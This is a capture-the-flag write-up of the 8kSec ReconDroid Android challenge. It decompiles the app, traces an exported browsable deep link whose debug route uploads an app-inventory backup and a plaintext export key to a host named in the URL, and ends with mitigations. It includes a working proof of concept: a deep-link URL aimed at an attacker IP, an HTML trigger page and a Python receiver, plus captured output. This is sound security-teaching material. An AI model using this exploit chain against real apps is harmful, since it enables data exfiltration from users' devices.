---
title: "ReconDroid - 8kSec (The Application Intelligence Provider)"
published: 2026-08-09
description: "A full walkthrough of the 8kSec ReconDroid challenge: a single web page that drives the app's debug deep link into exporting its application-intelligence backup - and its plaintext export key - to a server we control, using no permission the app does not already hold."
image: "/img/certs/8ksec/recondroid.jpg"
tags: [android, 8ksec, mobile-hacking-lab, deep-link, exported-components, exfiltration, aes-gcm, keystore, reverse-engineering]
category: "mobile"
chain: ["Browsable deep link", "debug?action=get_key", "auto-export (key auto-filled)", "multipart HTTP upload", "inventory + export key leaked"]
draft: false
---

## The challenge

ReconDroid is pitched as *The Application Intelligence Provider* - an app that inventories what is installed on the device, gathers some system information, and can **export** that intelligence as a backup, protected by a key it manages internally. The target package is `com.eightksec.recondroid`.

The brief 8kSec sets is specific, and honestly a little mean: build a **web page** that, when the victim opens it in their Android browser, makes ReconDroid run its export and send the result to a server we control - **without requesting any permission beyond those the app already holds**. No shell on the device, no extra grants, no "install this other app." Just a link.

So the investigation has to answer three questions, in order:

1. **Entry point** - how can a web page reach ReconDroid at all? The clue is a custom URI scheme, `recondroid://`.
2. **Sensitive operation** - what does the export action actually do, and how is its key handled?
3. **Destination** - can that operation be pointed at an HTTP endpoint we control?

The tools are the comfortable set: **jadx-gui** for the static work, **adb** to install and observe, and a browser plus a tiny Python HTTP receiver to catch the data.

## Installing and watching it run first

Before touching a decompiler, it is worth using the app the way a normal user would:

```bash
adb install -r ReconDroid.apk
```

Opening it, ReconDroid enumerates the installed applications and some device details, and it talks about an *export* protected by a *key* it generates and stores. The backup material lands under the app's own external directory:

```text
/storage/emulated/0/Android/data/com.eightksec.recondroid/files/Documents/backups
```

Two things already stand out. The app is clearly willing to package a meaningful amount of information about the device, and there is a *key* in the middle of it. So if we can trigger the export **and** that export carries the key with it, we get data in a form we can actually read.

## Decompiling in jadx-gui

Open the APK in **jadx-gui** and read it as Java-like source. The manifest sits under *Resources → AndroidManifest.xml*, which is usually where a challenge like this tells you where the door is.

The checklist we hunt for is the standard one: exported activities, `VIEW` / `BROWSABLE` intent filters (the ones a web page can reach), any custom URI scheme, and anything that smells of *debug*, *export*, *backup*, *key*, or *upload*. Good search terms to run across the decompiled sources:

```text
recondroid   get_key   debug   export   backup   upload
multipart     http      host    port     SecureKeyManager
generateExportKey   getCurrentKey   last_export_key
```

The goal is not to find a single interesting method and stop - it is to trace the whole path end to end:

```text
deep-link scheme  →  receiving activity  →  URI parsing
       →  export / debug action  →  key management
       →  multipart HTTP request  →  network upload
```

## The entry point: a browsable deep link

ReconDroid registers a custom scheme, `recondroid://`, on an exported, **browsable** activity. The `BROWSABLE` category is the important word: it means a navigation of the form `recondroid://…` is something the Android browser is allowed to hand straight to the app - no other app in the middle, just a link the browser resolves. That is exactly the surface the challenge wants us to abuse.

```xml
<activity android:name=".MainActivity" android:exported="true">
  <intent-filter>
    <action android:name="android.intent.action.MAIN"/>
    <category android:name="android.intent.category.LAUNCHER"/>
  </intent-filter>
  <intent-filter>
    <action android:name="android.intent.action.VIEW"/>
    <category android:name="android.intent.category.DEFAULT"/>
    <category android:name="android.intent.category.BROWSABLE"/>
    <data android:scheme="recondroid"/>
  </intent-filter>
</activity>
```

When the activity receives the `VIEW` intent, it reads the URI and routes on its host/path. The route that matters is `debug`, which accepts an `action` plus a destination (`protocol`, `host`, `port`) pulled **straight from the URI** and then runs the app's own export, sending the result to that destination. The destination is entirely attacker-controlled - it comes from the link, and there is no allow-list.

## The real finding: SecureKeyManager leaks the key

The class worth reading in full is `SecureKeyManager` (its decompiler metadata names the original `SecureKeyManager.kt`). It is responsible for generating, encrypting, and storing the export key, and it is where the genuine weakness lives.

The constructor sets up two storage mechanisms - a Keystore-backed master key and a `SharedPreferences` file:

```java
this.keyAlias = "ReconDroidExportKey";
this.prefs = context.getSharedPreferences("secure_prefs", 0);
```

`generateExportKey()` creates a random 32-byte key, Base64-encodes it, and stores an **encrypted** copy in `secure_prefs` - all correct so far:

```java
byte[] bArr = new byte[32];
new SecureRandom().nextBytes(bArr);
String exportKey = Base64.encodeToString(bArr, Base64.NO_WRAP);

SecretKey masterKey = getOrCreateMasterKey();
prefs.edit()
    .putString("encrypted_export_key", encryptWithMasterKey(exportKey, masterKey))
    .putLong("key_generation_time", System.currentTimeMillis())
    .apply();

storeKeyForDebugging(exportKey);   // <-- this is the problem
```

That last call undoes all the care. `storeKeyForDebugging()` writes the key out again, this time **in plaintext**, to a second preferences file:

```java
private final void storeKeyForDebugging(String key) {
    this.context.getSharedPreferences("debug_info", 0)
        .edit()
        .putString("last_export_key", key)   // plaintext, no encryption
        .putString("key_status", "active")
        .putLong("debug_timestamp", System.currentTimeMillis())
        .apply();
}
```

So the app keeps the same secret in two places: encrypted in `secure_prefs/encrypted_export_key`, and in clear text in `debug_info/last_export_key`. The encryption elsewhere is genuine - `getOrCreateMasterKey()` builds an AES/GCM key in the `AndroidKeyStore`:

```java
new KeyGenParameterSpec.Builder(this.keyAlias, PURPOSE_ENCRYPT | PURPOSE_DECRYPT)
    .setBlockModes("GCM")
    .setEncryptionPaddings("NoPadding")
    .setRandomizedEncryptionRequired(true)
    .build();
```

and the stored blob is a 12-byte GCM IV prepended to the ciphertext (tag included), Base64-encoded:

```java
byte[] iv = cipher.getIV();                 // 12 bytes
byte[] ct = cipher.doFinal(data.getBytes(Charsets.UTF_8));
return Base64.encodeToString(iv + ct, Base64.NO_WRAP);
```

The point of reading all of it is to be sure: the cryptography is implemented properly, so the only way the key gets out is the **debug plaintext copy** and whatever the export routine chooses to include. The relevant methods, at a glance:

| Method | What the code does | Why it matters |
|---|---|---|
| `generateExportKey()` | Random key → store encrypted copy → call debug storage | The key-generation and storage path |
| `storeKeyForDebugging()` | Writes the key **plaintext** to `debug_info` | The security weakness |
| `getCurrentKey()` | Decrypts and returns the stored key | The app can retrieve the real key internally |
| `encrypt/decryptWithMasterKey()` | AES-GCM with IV‖ciphertext, Base64 | The (correct) storage format |

## The exploit URL

Putting the entry point and the export together, the payload is just a URL. The `debug` route, asking for the key action, pointed at our receiver:

```text
recondroid://debug?action=get_key&protocol=http&host=<ATTACKER_IP>&port=7777
```

| URI part | Value | Role |
|---|---|---|
| scheme | `recondroid` | Routes the URI to ReconDroid |
| host | `debug` | Selects the debug route |
| `action` | `get_key` | The export/key action |
| `protocol` | `http` | Transport for the upload |
| `host` / `port` | attacker IP / `7777` | **Our** receiver - taken straight from the link |

## Building the proof of concept

The PoC is two small files: a web page that fires the deep link, and a Python receiver that records whatever the app posts.

`poc.html` - a button navigates to the `recondroid://` URL (a button keeps it within the browser's user-gesture rules, and makes the demo honest - the victim taps once):

```html
<h2>ReconDroid Export PoC</h2>
<button id="trigger">Trigger Deep Link</button>
<script>
  const SERVER_HOST = "192.168.1.2";
  const SERVER_PORT = "7777";
  document.getElementById("trigger").addEventListener("click", () => {
    const deeplink =
      "recondroid://debug?action=get_key" +
      "&protocol=http" +
      "&host=" + encodeURIComponent(SERVER_HOST) +
      "&port=" + encodeURIComponent(SERVER_PORT);
    window.location.href = deeplink;
  });
</script>
```

`poc_server.py` - a minimal HTTP receiver that saves each raw POST body to `captures/`, so we have server-side evidence rather than just a Toast on the phone:

```python
from http.server import BaseHTTPRequestHandler, HTTPServer
from datetime import datetime
from pathlib import Path

OUT = Path("captures"); OUT.mkdir(exist_ok=True)

class Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length)
        stamp = datetime.now().strftime("%Y%m%d-%H%M%S")
        out = OUT / f"capture-{stamp}.bin"
        out.write_bytes(body)
        print(f"[+] POST {self.path}  {self.headers.get('Content-Type')}  {len(body)} bytes -> {out}")
        resp = b"Upload received"
        self.send_response(200)
        self.send_header("Content-Length", str(len(resp)))
        self.end_headers()
        self.wfile.write(resp)

if __name__ == "__main__":
    print("[*] Listening on 0.0.0.0:7777")
    HTTPServer(("0.0.0.0", 7777), Handler).serve_forever()
```

Stand both up - the receiver on 7777, and a plain web server to host the page:

```bash
python3 poc_server.py                       # receiver on :7777
python3 -m http.server 8000 --bind 0.0.0.0  # host poc.html on :8000
```

## Running it

The victim opens `http://<ATTACKER_IP>:8000/poc.html` in the Android browser and taps **Trigger Deep Link**. The browser recognises the registered `recondroid://` scheme and offers to hand it to the app:

```text
Allow website to open ReconDroid?
```

This prompt is worth being honest about: it is shown, and the user accepts it. The challenge is "a web page that drives the export," not "a silent zero-click" - and one tap on a believable page ("Continue", "Open document", etc.) is exactly the kind of interaction users give away without thinking. After accepting, ReconDroid opens and reports:

```text
Debug: Auto-export enabled.
```

and the receiver immediately logs the upload:

```text
[+] POST /upload  multipart/form-data  1238 bytes -> captures/capture-20261123-170523.bin
```

No extra permission was requested on our side - the app used the `INTERNET` access it already had.

## What actually landed

The captured POST is a multipart body with two parts, and this is where the theory is confirmed by evidence rather than assumed. The first part is the backup file itself - the application inventory, with the **export key printed right in its header**:

```text
ReconDroid Application Backup
Generated: Mon Nov 23 17:03:18 GMT+02:00 2026
Total Applications: 1
Export Key: wdoUOhNaQSQ7dB0SEnWN30Ax5tSBnzyYnCkNjuopz9g=
Storage Location: /storage/emulated/0/Android/data/com.eightksec.recondroid/files/Documents/backups
==================================================
Application: Dummy App for Export
Package: com.example.dummy
Version: 1.0 (1)   Type: User   Status: Enabled   UID: 10001
Target SDK: 34   Min SDK: 24
Permissions (1):
  - android.permission.INTERNET
Activities (1):
  - com.example.dummy.MainActivity
```

and the second part hands us the **key again as its own field**:

```text
Content-Disposition: form-data; name="export_key"

wdoUOhNaQSQ7dB0SEnWN30Ax5tSBnzyYnCkNjuopz9g=
```

So the export does exactly what we needed: it packages the per-application intelligence (package names, UIDs, SDK levels, permissions, install/update dates, sizes) **and** ships the export key - the same secret `SecureKeyManager` was careful to encrypt at rest - in clear text to an endpoint chosen by a URL. On this test build the inventory contained the lab's "Dummy App for Export", but the structure (and the key) is the real thing; on a device with real apps the same backup carries the real inventory.

## The vulnerability, stated plainly

- `MainActivity` is exported with a **`BROWSABLE` `recondroid://`** scheme, so a web page can reach it with a single tap.
- The `debug` route runs the export with **no authentication** and takes the upload **destination straight from the URL** (`host`/`port`) - an open redirect for data.
- The export **includes the export key in clear text** (both in the backup header and as a dedicated form field), and `SecureKeyManager.storeKeyForDebugging()` separately keeps a plaintext copy in `debug_info/last_export_key`.
- None of this needs a permission we did not already have - which is precisely what the challenge asked us to prove.

## Mitigations

- **Do not expose sensitive operations through a browsable deep link.** An export like this should require an explicit, authenticated action inside the app, not an intent any web page can send.
- **Never take the destination from the URI.** Validate and allow-list where an export may go; a `host`/`port` read from a link is a data-exfiltration primitive.
- **Remove debug-only key persistence from production.** `storeKeyForDebugging()` writing `last_export_key` in plaintext defeats the Keystore-backed encryption used everywhere else.
- **Never put the key in the export.** The backup should not carry the secret that protects it - that turns a "sealed" backup into a self-decrypting one.
- **Require a real in-app confirmation** that an external intent cannot satisfy, so an export can never be driven entirely from a web page.

**Tools:** jadx-gui for static analysis · adb to install and observe · a browser + Python `http.server` receiver to host the page and capture the upload.
